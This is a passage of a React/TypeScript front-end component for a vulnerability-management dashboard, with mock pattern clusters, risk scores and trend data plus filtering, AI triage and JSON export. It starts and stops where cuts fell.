    vulnerabilities: ['VULN-005'],
    severity: 'high',
    commonRootCause: 'Authorization logic scattered across controllers without centralized policy enforcement',
    systemicIssue: true,
    affectedAssets: 15,
    trend: 'emerging',
    recommendation: 'Implement centralized authorization service (OPA/ORY). Adopt attribute-based access control (ABAC). Conduct access control matrix audit.'
  },
  {
    id: 'cluster-6',
    name: 'Information Disclosure Chain',
    type: 'information-disclosure',
    vulnerabilities: ['VULN-006'],
    severity: 'medium',
    commonRootCause: 'Development-focused error handling not hardened for production',
    systemicIssue: false,
    affectedAssets: 4,
    trend: 'declining',
    recommendation: 'Enforce production error handling standards. Implement generic error responses. Deploy log aggregation separate from user-facing responses.'
  },
  {
    id: 'cluster-7',
    name: 'Denial of Service Vulnerabilities',
    type: 'denial-of-service',
    vulnerabilities: ['VULN-007'],
    severity: 'high',
    commonRootCause: 'Missing rate limiting and resource quota enforcement at API gateway',
    systemicIssue: true,
    affectedAssets: 18,
    trend: 'stable',
    recommendation: 'Deploy API gateway with global rate limiting. Implement resource quotas per tenant/user. Configure auto-scaling policies for traffic spikes.'
  }
];

const mockTrendData: TrendData[] = [
  { period: 'Week 1', critical: 2, high: 5, medium: 8, low: 12, aiScore: 72 },
  { period: 'Week 2', critical: 3, high: 6, medium: 10, low: 10, aiScore: 75 },
  { period: 'Week 3', critical: 2, high: 4, medium: 7, low: 9, aiScore: 71 },
  { period: 'Week 4', critical: 4, high: 8, medium: 12, low: 11, aiScore: 82 },
  { period: 'Week 5', critical: 3, high: 7, medium: 9, low: 8, aiScore: 78 },
  { period: 'Week 6', critical: 5, high: 9, medium: 11, low: 10, aiScore: 86 },
  { period: 'Week 7', critical: 4, high: 7, medium: 8, low: 7, aiScore: 81 },
  { period: 'Week 8', critical: 6, high: 10, medium: 13, low: 9, aiScore: 91 }
];

const mockRiskSummary: AIRiskSummary = {
  overallRiskScore: 84,
  riskLevel: 'high',
  totalVulns: 47,
  criticalCount: 6,
  highCount: 12,
  mediumCount: 18,
  lowCount: 11,
  avgAiScore: 82.3,
  topRisks: mockVulnerabilities.slice(0, 5),
  emergingPatterns: mockPatternClusters.filter(p => p.trend === 'emerging'),
  exploitabilityIndex: 78,
  businessImpactScore: 87,
  remediationProgress: 34,
  predictedNewVulns: 8,
  timeToRemediate: '21 days'
};

// ============================================================================
// HELPER COMPONENTS
// ============================================================================

const SeverityBadge: React.FC<{ severity: string; className?: string }> = ({ severity, className = '' }) => {
  const config: Record<string, { color: string; icon: React.ReactNode; label: string }> = {
    critical: { color: 'bg-red-500/20 text-red-400 border-red-500/30', icon: <Skull className="w-3 h-3" />, label: 'Critical' },
    high: { color: 'bg-orange-500/20 text-orange-400 border-orange-500/30', icon: <AlertTriangle className="w-3 h-3" />, label: 'High' },
    medium: { color: 'bg-yellow-500/20 text-yellow-400 border-yellow-500/30', icon: <AlertCircle className="w-3 h-3" />, label: 'Medium' },
    low: { color: 'bg-blue-500/20 text-blue-400 border-blue-500/30', icon: <Info className="w-3 h-3" />, label: 'Low' },
    info: { color: 'bg-gray-500/20 text-gray-400 border-gray-500/30', icon: <Info className="w-3 h-3" />, label: 'Info' }
  };

  const { color, icon, label } = config[severity] || config.info;

  return (
    <Badge variant="outline" className={`${color} ${className} gap-1`}>
      {icon}
      {label}
    </Badge>
  );
};

const RiskScoreGauge: React.FC<{ score: number; size?: 'sm' | 'md' | 'lg'; showLabel?: boolean }> = ({ 
  score, 
  size = 'md',
  showLabel = true 
}) => {
  const getColor = (score: number) => {
    if (score >= 85) return 'text-red-400';
    if (score >= 70) return 'text-orange-400';
    if (score >= 50) return 'text-yellow-400';
    if (score >= 30) return 'text-blue-400';
    return 'text-green-400';
  };

  const getBgColor = (score: number) => {
    if (score >= 85) return 'bg-red-500/20';
    if (score >= 70) return 'bg-orange-500/20';
    if (score >= 50) return 'bg-yellow-500/20';
    if (score >= 30) return 'bg-blue-500/20';
    return 'bg-green-500/20';
  };

  const sizeClasses = {
    sm: 'w-12 h-12 text-sm',
    md: 'w-20 h-20 text-xl',
    lg: 'w-32 h-32 text-3xl'
  };

  return (
    <div className={`relative ${sizeClasses[size]} rounded-full ${getBgColor(score)} flex items-center justify-center`}>
      <span className={`font-bold ${getColor(score)}`}>{score}</span>
      {showLabel && size !== 'sm' && (
        <span className={`absolute -bottom-5 text-xs ${getColor(score)}`}>AI Score</span>
      )}
    </div>
  );
};

const TrendIndicator: React.FC<{ direction: 'increasing' | 'stable' | 'decreasing' }> = ({ direction }) => {
  const config = {
    increasing: { icon: <ArrowUpRight className="w-4 h-4" />, color: 'text-red-400', label: 'Increasing' },
    stable: { icon: <Minus className="w-4 h-4" />, color: 'text-yellow-400', label: 'Stable' },
    decreasing: { icon: <ArrowDownRight className="w-4 h-4" />, color: 'text-green-400', label: 'Decreasing' }
  };

  const { icon, color, label } = config[direction];

  return (
    <div className={`flex items-center gap-1 ${color}`} title={label}>
      {icon}
      <span className="text-xs">{label}</span>
    </div>
  );
};

const AssetTypeIcon: React.FC<{ type: string }> = ({ type }) => {
  const icons: Record<string, React.ReactNode> = {
    web: <Globe className="w-4 h-4" />,
    api: <Code className="w-4 h-4" />,
    network: <Network className="w-4 h-4" />,
    database: <Database className="w-4 h-4" />,
    cloud: <Cloud className="w-4 h-4" />,
    container: <Container className="w-4 h-4" />
  };

  return React.createElement(React.Fragment, null, icons[type] || React.createElement(Server, { className: "w-4 h-4" }));
};

// ============================================================================
// MAIN COMPONENT
// ============================================================================

export interface AiAnalysisProps {
  className?: string;
  compact?: boolean;
}

export const AiAnalysis: React.FC<AiAnalysisProps> = ({ className = '', compact = false }) => {
  // State management
  const [vulnerabilities, setVulnerabilities] = useState<AIVulnerability[]>(mockVulnerabilities);
  const [selectedVuln, setSelectedVuln] = useState<AIVulnerability | null>(null);
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [activeTab, setActiveTab] = useState('overview');
  const [searchQuery, setSearchQuery] = useState('');
  const [severityFilter, setSeverityFilter] = useState<string>('all');
  const [sortBy, setSortBy] = useState<'aiScore' | 'cvss' | 'exploitability' | 'date'>('aiScore');
  const [sortOrder, setSortOrder] = useState<'asc' | 'desc'>('desc');
  const [selectedVulns, setSelectedVulns] = useState<Set<string>>(new Set());
  const [showDetailDialog, setShowDetailDialog] = useState(false);
  const [expandedRows, setExpandedRows] = useState<Set<string>>(new Set());
  const [riskSummary, setRiskSummary] = useState<AIRiskSummary>(mockRiskSummary);

  // Filter and sort vulnerabilities
  const filteredVulns = useMemo(() => {
    let result = [...vulnerabilities];

    // Apply search filter
    if (searchQuery) {
      const query = searchQuery.toLowerCase();
      result = result.filter(v => 
        v.title.toLowerCase().includes(query) ||
        v.asset.toLowerCase().includes(query) ||
        v.category.toLowerCase().includes(query) ||
        v.cveId?.toLowerCase().includes(query) ||
        v.description.toLowerCase().includes(query)
      );
    }

    // Apply severity filter
    if (severityFilter !== 'all') {
      result = result.filter(v => v.severity === severityFilter);
    }

    // Apply sorting
    result.sort((a, b) => {
      let comparison = 0;
      switch (sortBy) {
        case 'aiScore':
          comparison = a.aiRiskScore - b.aiRiskScore;
          break;
        case 'cvss':
          comparison = a.cvssScore - b.cvssScore;
          break;
        case 'exploitability':
          comparison = a.exploitability - b.exploitability;
          break;
        case 'date':
          comparison = new Date(a.discoveredAt).getTime() - new Date(b.discoveredAt).getTime();
          break;
      }
      return sortOrder === 'desc' ? -comparison : comparison;
    });

    return result;
  }, [vulnerabilities, searchQuery, severityFilter, sortBy, sortOrder]);

  // Handle bulk selection
  const toggleSelectAll = useCallback(() => {
    if (selectedVulns.size === filteredVulns.length) {
      setSelectedVulns(new Set());
    } else {
      setSelectedVulns(new Set(filteredVulns.map(v => v.id)));
    }
  }, [selectedVulns, filteredVulns]);

  const toggleSelectVuln = useCallback((id: string) => {
    setSelectedVulns(prev => {
      const next = new Set(prev);
      if (next.has(id)) {
        next.delete(id);
      } else {
        next.add(id);
      }
      return next;
    });
  }, []);

  // Toggle row expansion
  const toggleRowExpand = useCallback((id: string) => {
    setExpandedRows(prev => {
      const next = new Set(prev);
      if (next.has(id)) {
        next.delete(id);
      } else {
        next.add(id);
      }
      return next;
    });
  }, []);

  // Simulate AI analysis
  const runAIAnalysis = useCallback(async () => {
    setIsAnalyzing(true);
    try {
      const response = await fetch('/api/ai/analysis?XTransformPort=3000', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ vulnerabilities: vulnerabilities.map(v => v.id) })
      });
      
      if (response.ok) {
        const data = await response.json();
        // Update with AI-analyzed data
        setRiskSummary(data.riskSummary || mockRiskSummary);
      }
    } catch (error) {
      console.error('AI Analysis failed:', error);
    } finally {
      setIsAnalyzing(false);
    }
  }, [vulnerabilities]);

  // Run AI triage
  const runAITriage = useCallback(async () => {
    setIsAnalyzing(true);
    try {
      const response = await fetch('/api/ai/triage?XTransformPort=3000', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ 
          vulnerabilityIds: Array.from(selectedVulns),
          options: { includeRecommendations: true, includePatterns: true }
        })
      });
      
      if (response.ok) {
        const data = await response.json();
        // Update vulnerabilities with triage results
        if (data.prioritizedVulns) {
          setVulnerabilities(prev => prev.map(v => {
            const updated = data.prioritizedVulns.find((u: AIVulnerability) => u.id === v.id);
            return updated || v;
          }));
        }
      }
    } catch (error) {
      console.error('AI Triage failed:', error);
    } finally {
      setIsAnalyzing(false);
    }
  }, [selectedVulns]);

  // Export findings
  const exportFindings = useCallback(() => {
    const exportData = {
      generatedAt: new Date().toISOString(),
      riskSummary,
      vulnerabilities: selectedVulns.size > 0 
        ? vulnerabilities.filter(v => selectedVulns.has(v.id))
        : vulnerabilities,
      patternClusters: mockPatternClusters,
      trends: mockTrendData
    };
    
    const blob = new Blob([JSON.stringify(exportData, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `ai-analysis-${new Date().toISOString().split('T')[0]}.json`;
    a.click();
    URL.revokeObjectURL(url);
  }, [riskSummary, vulnerabilities, selectedVulns]);

  // Open vulnerability detail
  const openVulnDetail = useCallback((vuln: AIVulnerability) => {
    setSelectedVuln(vuln);
    setShowDetailDialog(true);
  }, []);

  // Compact mode for embedding
  if (compact) {
    return (
      <Card className={`${className}`}>
        <CardHeader className="pb-3">
          <div className="flex items-center justify-between">
            <CardTitle className="text-lg flex items-center gap-2">
              <Brain className="w-5 h-5 text-purple-400" />
              AI Risk Analysis
            </CardTitle>
            <RiskScoreGauge score={riskSummary.overallRiskScore} size="sm" />
          </div>
        </CardHeader>
        <CardContent>
          <div className="space-y-3">
            <div className="grid grid-cols-4 gap-2 text-center">
              <div className="p-2 rounded bg-red-500/10">
                <div className="text-lg font-bold text-red-400">{riskSummary.criticalCount}</div>
                <div className="text-xs text-muted-foreground">Critical</div>
              </div>
              <div className="p-2 rounded bg-orange-500/10">
                <div className="text-lg font-bold text-orange-400">{riskSummary.highCount}</div>
                <div className="text-xs text-muted-foreground">High</div>
              </div>
              <div className="p-2 rounded bg-yellow-500/10">
                <div className="text-lg font-bold text-yellow-400">{riskSummary.mediumCount}</div>
                <div className="text-xs text-muted-foreground">Medium</div>
              </div>
              <div className="p-2 rounded bg-blue-500/10">
                <div className="text-lg font-bold text-blue-400">{riskSummary.lowCount}</div>
                <div className="text-xs text-muted-foreground">Low</div>
              </div>
            </div>
            <Button 
              variant="outline" 
              size="sm" 
              className="w-full"
              onClick={() => {/* Expand to full view */}}
            >
              View Full Analysis
            </Button>
          </div>
        </CardContent>
      </Card>
    );
  }

  return (
    <div className={`space-y-6 ${className}`}>
      {/* Header */}
      <div className="flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4">
        <div className="flex items-center gap-3">
          <div className="p-2 rounded-xl bg-gradient-to-br from-purple-500/20 to-pink-500/20 border border-purple-500/30">
            <Brain className="w-6 h-6 text-purple-400" />
          </div>
          <div>
            <h2 className="text-2xl font-bold flex items-center gap-2">
              AI-Powered Vulnerability Analysis
              <Badge variant="outline" className="gap-1 bg-purple-500/10 text-purple-400 border-purple-500/30">
                <Sparkles className="w-3 h-3" />
                ML Enhanced
              </Badge>
            </h2>
            <p className="text-muted-foreground text-sm">
              Advanced threat intelligence, predictive scoring, and automated remediation
            </p>
          </div>
        </div>
        <div className="flex items-center gap-2">
          <Button
            variant="outline"
            size="sm"
            onClick={runAIAnalysis}
            disabled={isAnalyzing}
            className="gap-2"
          >
            {isAnalyzing ? (
              <Loader2 className="w-4 h-4 animate-spin" />
            ) : (
              <Sparkles className="w-4 h-4" />
            )}
            Re-Analyze
          </Button>
          <Button
            variant="outline"
            size="sm"
            onClick={exportFindings}
            className="gap-2"
          >
            <Download className="w-4 h-4" />
            Export
          </Button>
        </div>
      </div>

      {/* Main Content */}
      <Tabs value={activeTab} onValueChange={setActiveTab} className="space-y-6">
        <TabsList className="grid w-full grid-cols-4 lg:w-auto lg:inline-grid">
          <TabsTrigger value="overview" className="gap-2">
            <BarChart3 className="w-4 h-4" />
            Overview
          </TabsTrigger>
          <TabsTrigger value="vulnerabilities" className="gap-2">
            <ShieldAlert className="w-4 h-4" />
            Vulnerabilities
          </TabsTrigger>
          <TabsTrigger value="patterns" className="gap-2">
            <GitBranch className="w-4 h-4" />
            Patterns
          </TabsTrigger>
          <TabsTrigger value="trends" className="gap-2">
            <TrendingUp className="w-4 h-4" />
            Trends
          </TabsTrigger>
        </TabsList>

        {/* Overview Tab */}
        <TabsContent value="overview" className="space-y-6">
          {/* Risk Summary Cards */}
          <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
            {/* Overall AI Risk Score */}
            <Card className="relative overflow-hidden">
              <CardContent className="p-6">
                <div className="flex items-center justify-between">
                  <div>
                    <p className="text-sm text-muted-foreground flex items-center gap-1">
                      <Brain className="w-4 h-4" /> Overall AI Risk Score
                    </p>
                    <p className="text-4xl font-bold mt-2 text-transparent bg-clip-text bg-gradient-to-r from-red-400 to-orange-400">
                      {riskSummary.overallRiskScore}
                    </p>
                    <SeverityBadge severity={riskSummary.riskLevel} className="mt-2" />
                  </div>
                  <RiskScoreGauge score={riskSummary.overallRiskScore} size="lg" showLabel={false} />
                </div>
                <div className="mt-4 pt-4 border-t border-border">
                  <div className="flex items-center justify-between text-sm">
                    <span className="text-muted-foreground">Risk Level</span>
                    <TrendIndicator direction={riskSummary.overallRiskScore > 80 ? 'increasing' : 'stable'} />
                  </div>
                </div>
              </CardContent>
              <div className="absolute top-0 right-0 w-32 h-32 bg-gradient-to-bl from-red-500/10 to-transparent rounded-full blur-2xl" />
            </Card>

            {/* Exploitability Index */}
            <Card>
              <CardContent className="p-6">
                <p className="text-sm text-muted-foreground flex items-center gap-1">
                  <Crosshair className="w-4 h-4" /> Exploitability Index
                </p>
                <p className="text-4xl font-bold mt-2 text-orange-400">
                  {riskSummary.exploitabilityIndex}
                </p>
                <Progress value={riskSummary.exploitabilityIndex} className="mt-3 h-2" />
                <div className="mt-4 space-y-2 text-sm">
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Active Exploits</span>
                    <span className="text-red-400">{vulnerabilities.filter(v => v.threatIntel.activeExploits).length}</span>
                  </div>
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Avg. Exploit Window</span>
                    <span className="text-yellow-400">&lt; 14 days</span>
                  </div>
                </div>
              </CardContent>
            </Card>

            {/* Business Impact Score */}
            <Card>
              <CardContent className="p-6">
                <p className="text-sm text-muted-foreground flex items-center gap-1">
                  <BriefcaseIcon className="w-4 h-4" /> Business Impact
                </p>
                <p className="text-4xl font-bold mt-2 text-yellow-400">
                  {riskSummary.businessImpactScore}
                </p>
                <Progress value={riskSummary.businessImpactScore} className="mt-3 h-2" />
                <div className="mt-4 space-y-2 text-sm">
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Critical Assets Affected</span>
                    <span className="text-red-400">{vulnerabilities.filter(v => v.businessImpact === 'critical').length}</span>
                  </div>
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Predicted New Vulns</span>
                    <span className="text-blue-400">~{riskSummary.predictedNewVulns}/mo</span>
                  </div>
                </div>
              </CardContent>
            </Card>

            {/* Remediation Progress */}
            <Card>
              <CardContent className="p-6">
                <p className="text-sm text-muted-foreground flex items-center gap-1">
                  <Wrench className="w-4 h-4" /> Remediation Progress
                </p>
                <p className="text-4xl font-bold mt-2 text-green-400">
                  {riskSummary.remediationProgress}%
                </p>
                <Progress value={riskSummary.remediationProgress} className="mt-3 h-2" />
                <div className="mt-4 space-y-2 text-sm">
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Est. Time to Remediate</span>
                    <span className="text-blue-400">{riskSummary.timeToRemediate}</span>
                  </div>
                  <div className="flex justify-between">
                    <span className="text-muted-foreground">Total Vulnerabilities</span>
                    <span className="text-muted-foreground">{riskSummary.totalVulns}</span>
                  </div>
                </div>
              </CardContent>
            </Card>
          </div>

          {/* Top Risks & Emerging Patterns */}
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
            {/* Top AI-Ranked Risks */}
            <Card>
              <CardHeader className="pb-3">
                <CardTitle className="text-base flex items-center gap-2">
                  <Flame className="w-5 h-5 text-orange-400" />
                  Top AI-Ranked Risks
                </CardTitle>
                <CardDescription>Vulnerabilities prioritized by AI risk scoring</CardDescription>
              </CardHeader>
              <CardContent>
                <ScrollArea className="max-h-[360px]">
                  <div className="space-y-3">
                    {riskSummary.topRisks.map((vuln, index) => (
                      <div
                        key={vuln.id}
                        className="p-3 rounded-lg bg-background/50 border border-border hover:border-primary/50 cursor-pointer transition-colors"
                        onClick={() => openVulnDetail(vuln)}
                      >
                        <div className="flex items-start justify-between gap-3">
                          <div className="flex items-start gap-3 min-w-0">
                            <div className={`flex-shrink-0 w-6 h-6 rounded-full flex items-center justify-center text-xs font-bold ${
                              index < 3 ? 'bg-gradient-to-r from-red-500 to-orange-500 text-white' : 'bg-muted text-muted-foreground'
                            }`}>
                              {index + 1}
                            </div>
                            <div className="min-w-0">
                              <p className="font-medium text-sm truncate">{vuln.title}</p>
                              <p className="text-xs text-muted-foreground truncate">{vuln.asset}</p>
                            </div>
                          </div>
                          <div className="flex-shrink-0 flex flex-col items-end gap-1">
                            <RiskScoreGauge score={vuln.aiRiskScore} size="sm" />
                            <SeverityBadge severity={vuln.severity} />
                          </div>
                        </div>
                      </div>
                    ))}
                  </div>
                </ScrollArea>
              </CardContent>
            </Card>

            {/* Emerging Patterns */}
            <Card>
              <CardHeader className="pb-3">
                <CardTitle className="text-base flex items-center gap-2">
                  <Radar className="w-5 h-5 text-purple-400" />
                  Emerging Patterns
                </CardTitle>
                <CardDescription>AI-detected vulnerability clusters requiring attention</CardDescription>
              </CardHeader>
              <CardContent>
                <ScrollArea className="max-h-[360px]">
                  <div className="space-y-3">
                    {riskSummary.emergingPatterns.map((pattern) => (
                      <div
                        key={pattern.id}
                        className="p-3 rounded-lg bg-background/50 border border-border hover:border-purple-500/50 cursor-pointer transition-colors"
                        onClick={() => setActiveTab('patterns')}
                      >
                        <div className="flex items-start justify-between gap-3">
                          <div className="min-w-0">
                            <div className="flex items-center gap-2 mb-1">
                              <Badge variant="outline" className="gap-1 text-xs bg-purple-500/10 text-purple-400 border-purple-500/30">
                                <GitBranch className="w-3 h-3" />
                                {pattern.type}
                              </Badge>
                              {pattern.systemicIssue && (
                                <Badge variant="outline" className="gap-1 text-xs bg-red-500/10 text-red-400 border-red-500/30">
                                  <AlertTriangle className="w-3 h-3" />
                                  Systemic
                                </Badge>
                              )}
                            </div>
                            <p className="font-medium text-sm">{pattern.name}</p>
                            <p className="text-xs text-muted-foreground mt-1 line-clamp-2">
                              {pattern.commonRootCause}
                            </p>
                          </div>
                          <div className="flex-shrink-0 text-right">
                            <SeverityBadge severity={pattern.severity} />
                            <p className="text-xs text-muted-foreground mt-1">
                              {pattern.affectedAssets} assets
                            </p>
                          </div>
                        </div>
                      </div>
                    ))}
                  </div>
                </ScrollArea>
              </CardContent>
            </Card>
          </div>
        </TabsContent>

        {/* Vulnerabilities Tab */}
        <TabsContent value="vulnerabilities" className="space-y-4">
          {/* Filters and Actions */}
          <Card>
            <CardContent className="p-4">
              <div className="flex flex-col lg:flex-row items-start lg:items-center gap-4">
                {/* Search */}
                <div className="relative flex-1 w-full lg:max-w-md">
                  <Search className="absolute left-3 top-1/2 transform -translate-y-1/2 w-4 h-4 text-muted-foreground" />
                  <Input
                    placeholder="Search vulnerabilities..."
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    className="pl-10"
                  />
                </div>

                {/* Filters */}
                <div className="flex flex-wrap items-center gap-3">
                  <Select value={severityFilter} onValueChange={setSeverityFilter}>
                    <SelectTrigger className="w-[140px]">
                      <SelectValue placeholder="Severity" />
                    </SelectTrigger>
                    <SelectContent>
                      <SelectItem value="all">All Severities</SelectItem>
                      <SelectItem value="critical">Critical</SelectItem>
                      <SelectItem value="high">High</SelectItem>
                      <SelectItem value="medium">Medium</SelectItem>
                      <SelectItem value="low">Low</SelectItem>
                    </SelectContent>
                  </Select>

                  <Select value={sortBy} onValueChange={(value) => setSortBy(value as typeof sortBy)}>
                    <SelectTrigger className="w-[160px]">
                      <SelectValue placeholder="Sort By" />
                    </SelectTrigger>
                    <SelectContent>
                      <SelectItem value="aiScore">AI Risk Score</SelectItem>
                      <SelectItem value="cvss">CVSS Score</SelectItem>
                      <SelectItem value="exploitability">Exploitability</SelectItem>
                      <SelectItem value="date">Discovery Date</SelectItem>
                    </SelectContent>
                  </Select>

                  <Button
                    variant="ghost"
                    size="icon"
                    onClick={() => setSortOrder(prev => prev === 'asc' ? 'desc' : 'asc')}
                  >
                    {sortOrder === 'asc' ? <SortAsc className="w-4 h-4" /> : <SortDesc className="w-4 h-4" />}
                  </Button>
                </div>

                {/* Bulk Actions */}
                <div className="flex items-center gap-2 ml-auto">
                  {selectedVulns.size > 0 && (
                    <>
                      <Button
                        size="sm"
                        variant="outline"
                        onClick={runAITriage}
                        disabled={isAnalyzing}
                        className="gap-2"
                      >
                        {isAnalyzing ? (
                          <Loader2 className="w-4 h-4 animate-spin" />
                        ) : (
                          <Brain className="w-4 h-4" />
                        )}
                        AI Triage ({selectedVulns.size})
                      </Button>
                      <Button
                        size="sm"
                        variant="default"
                        onClick={exportFindings}
                        className="gap-2"
                      >
                        <Download className="w-4 h-4" />
                        Export Selected
                      </Button>
                    </>
                  )}
                </div>
              </div>
            </CardContent>
          </Card>

          {/* Vulnerability Table */}
          <Card>
            <CardContent className="p-0">
              <ScrollArea className="max-h-[600px]">
                <table className="w-full">
                  <thead className="sticky top-0 bg-background border-b">
                    <tr>
                      <th className="p-4 text-left">
                        <Checkbox
                          checked={selectedVulns.size === filteredVulns.length && filteredVulns.length > 0}
                          onCheckedChange={toggleSelectAll}
                        />
                      </th>
                      <th className="p-4 text-left text-sm font-medium text-muted-foreground">Vulnerability</th>
                      <th className="p-4 text-left text-sm font-medium text-muted-foreground hidden md:table-cell">Asset</th>
                      <th className="p-4 text-center text-sm font-medium text-muted-foreground">CVSS</th>
                      <th className="p-4 text-center text-sm font-medium text-muted-foreground">AI Score</th>
                      <th className="p-4 text-center text-sm font-medium text-muted-foreground hidden lg:table-cell">Exploit</th>
                      <th className="p-4 text-left text-sm font-medium text-muted-foreground">Trend</th>
                      <th className="p-4 text-right text-sm font-medium text-muted-foreground">Actions</th>
                    </tr>
                  </thead>
                  <tbody>
                    {filteredVulns.map((vuln) => (
                      <React.Fragment key={vuln.id}>
                        <tr 
                          className="border-b hover:bg-muted/50 transition-colors cursor-pointer"
                          onClick={() => toggleRowExpand(vuln.id)}
                        >
                          <td className="p-4" onClick={(e) => e.stopPropagation()}>
                            <Checkbox
                              checked={selectedVulns.has(vuln.id)}
                              onCheckedChange={() => toggleSelectVuln(vuln.id)}
                            />
                          </td>
                          <td className="p-4">
                            <div className="flex items-center gap-3">
                              <AssetTypeIcon type={vuln.assetType} />
                              <div>
                                <p className="font-medium text-sm">{vuln.title}</p>
                                <div className="flex items-center gap-2 mt-1">
                                  <SeverityBadge severity={vuln.severity} />
                                  {vuln.cveId && (
                                    <span className="text-xs text-muted-foreground font-mono">{vuln.cveId}</span>
                                  )}
                                </div>
                              </div>
                            </div>
                          </td>
                          <td className="p-4 hidden md:table-cell">
                            <p className="text-sm text-muted-foreground truncate max-w-[200px]">{vuln.asset}</p>
                          </td>
                          <td className="p-4 text-center">
                            <span className={`font-mono font-bold ${
                              vuln.cvssScore >= 9 ? 'text-red-400' :
                              vuln.cvssScore >= 7 ? 'text-orange-400' :
                              vuln.cvssScore >= 4 ? 'text-yellow-400' : 'text-blue-400'
                            }`}>
                              {vuln.cvssScore.toFixed(1)}
                            </span>
                          </td>
                          <td className="p-4 text-center">
                            <div className="flex justify-center">
                              <RiskScoreGauge score={vuln.aiRiskScore} size="sm" showLabel={false} />
                            </div>
                          </td>
                          <td className="p-4 text-center hidden lg:table-cell">
                            <div className="flex flex-col items-center gap-1">
                              <Progress value={vuln.exploitability} className="w-12 h-1.5" />
                              <span className="text-xs text-muted-foreground">{vuln.exploitability}%</span>
                            </div>
                          </td>
                          <td className="p-4">
                            <TrendIndicator direction={vuln.trendDirection} />
                          </td>
                          <td className="p-4 text-right">
                            <Button
                              variant="ghost"
                              size="sm"
                              onClick={(e) => {
                                e.stopPropagation();
                                openVulnDetail(vuln);
                              }}
                            >
                              <Maximize2 className="w-4 h-4" />
                            </Button>
                          </td>
                        </tr>
                        {/* Expanded Row */}
                        {expandedRows.has(vuln.id) && (
                          <tr className="bg-muted/30">
                            <td colSpan={8} className="p-4">
                              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
                                {/* AI Explanation */}
                                <div className="md:col-span-2 lg:col-span-2">
                                  <div className="flex items-center gap-2 mb-2">
                                    <Bot className="w-4 h-4 text-purple-400" />
                                    <span className="font-medium text-sm">AI Analysis</span>
                                    <Badge variant="outline" className="text-xs gap-1">
                                      Confidence: {vuln.aiConfidence}%
                                    </Badge>
                                  </div>
                                  <p className="text-sm text-muted-foreground">{vuln.aiExplanation}</p>
                                  
                                  <div className="flex items-center gap-2 mt-3 mb-2">
                                    <Skull className="w-4 h-4 text-red-400" />
                                    <span className="font-medium text-sm">Attack Scenario</span>
                                  </div>
                                  <p className="text-sm text-muted-foreground">{vuln.attackScenario}</p>
                                </div>

                                {/* Quick Stats */}
                                <div className="space-y-3">
                                  <div className="p-3 rounded-lg bg-background border">
                                    <p className="text-xs text-muted-foreground mb-2">Threat Intelligence</p>
                                    <div className="space-y-2 text-sm">
                                      <div className="flex justify-between">
                                        <span>Active Exploits</span>
                                        {vuln.threatIntel.activeExploits ? (
                                          <Badge variant="destructive" className="text-xs">Yes</Badge>
                                        ) : (
                                          <Badge variant="outline" className="text-xs">No</Badge>
                                        )}
                                      </div>
                                      <div className="flex justify-between">
                                        <span>Dark Web Mentions</span>
                                        <span>{vuln.threatIntel.darkWebMentions}</span>
                                      </div>
                                      <div className="flex justify-between">
                                        <span>Patch Available</span>
                                        {vuln.threatIntel.patchAvailable ? (
                                          <CheckCircle2 className="w-4 h-4 text-green-400" />
                                        ) : (
                                          <XCircle className="w-4 h-4 text-red-400" />
                                        )}
                                      </div>
                                      <div className="flex justify-between">
                                        <span>Exploit Window</span>
                                        <span className="text-orange-400">{vuln.predictedExploitWindow}</span>
                                      </div>
                                    </div>
                                  </div>

                                  <div className="p-3 rounded-lg bg-background border">
                                    <p className="text-xs text-muted-foreground mb-2">Affected Components</p>
                                    <div className="flex flex-wrap gap-1">
                                      {vuln.affectedComponents.slice(0, 3).map((comp, i) => (
                                        <Badge key={i} variant="secondary" className="text-xs">{comp}</Badge>
                                      ))}
                                      {vuln.affectedComponents.length > 3 && (
                                        <Badge variant="secondary" className="text-xs">
                                          +{vuln.affectedComponents.length - 3} more
                                        </Badge>
                                      )}
                                    </div>
                                  </div>
                                </div>
                              </div>
                            </td>
                          </tr>
                        )}
                      </React.Fragment>
                    ))}
                  </tbody>
                </table>
                
                {filteredVulns.length === 0 && (
                  <div className="p-8 text-center text-muted-foreground">
                    <ShieldAlert className="w-12 h-12 mx-auto mb-3 opacity-50" />
                    <p>No vulnerabilities match your filters</p>
                  </div>
                )}
              </ScrollArea>
            </CardContent>
          </Card>
        </TabsContent>

        {/* Patterns Tab */}
        <TabsContent value="patterns" className="space-y-4">
          <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-4">
            {mockPatternClusters.map((pattern) => (
              <Card 
                key={pattern.id} 
                className="hover:border-purple-500/50 transition-colors cursor-pointer"
                onClick={() => {
                  // Filter vulnerabilities to show only those in this pattern
                  setSearchQuery('');
                  setSeverityFilter('all');
                  setActiveTab('vulnerabilities');
                }}
              >
                <CardHeader className="pb-3">
                  <div className="flex items-start justify-between">
                    <div className="flex items-center gap-2">
                      <div className={`p-2 rounded-lg ${
                        pattern.trend === 'emerging' ? 'bg-red-500/20' :
                        pattern.trend === 'stable' ? 'bg-yellow-500/20' : 'bg-green-500/20'
                      }`}>
                        <GitBranch className="w-4 h-4" />
                      </div>
                      <div>
                        <CardTitle className="text-base">{pattern.name}</CardTitle>
                        <Badge variant="outline" className="mt-1 text-xs capitalize">
                          {pattern.type.replace('-', ' ')}
                        </Badge>
                      </div>
                    </div>
                    <SeverityBadge severity={pattern.severity} />
                  </div>
                </CardHeader>
                <CardContent>
                  <p className="text-sm text-muted-foreground mb-4 line-clamp-2">
                    {pattern.commonRootCause}
                  </p>
                  
                  <div className="space-y-3">
                    <div className="flex items-center justify-between text-sm">
                      <span className="text-muted-foreground">Affected Assets</span>
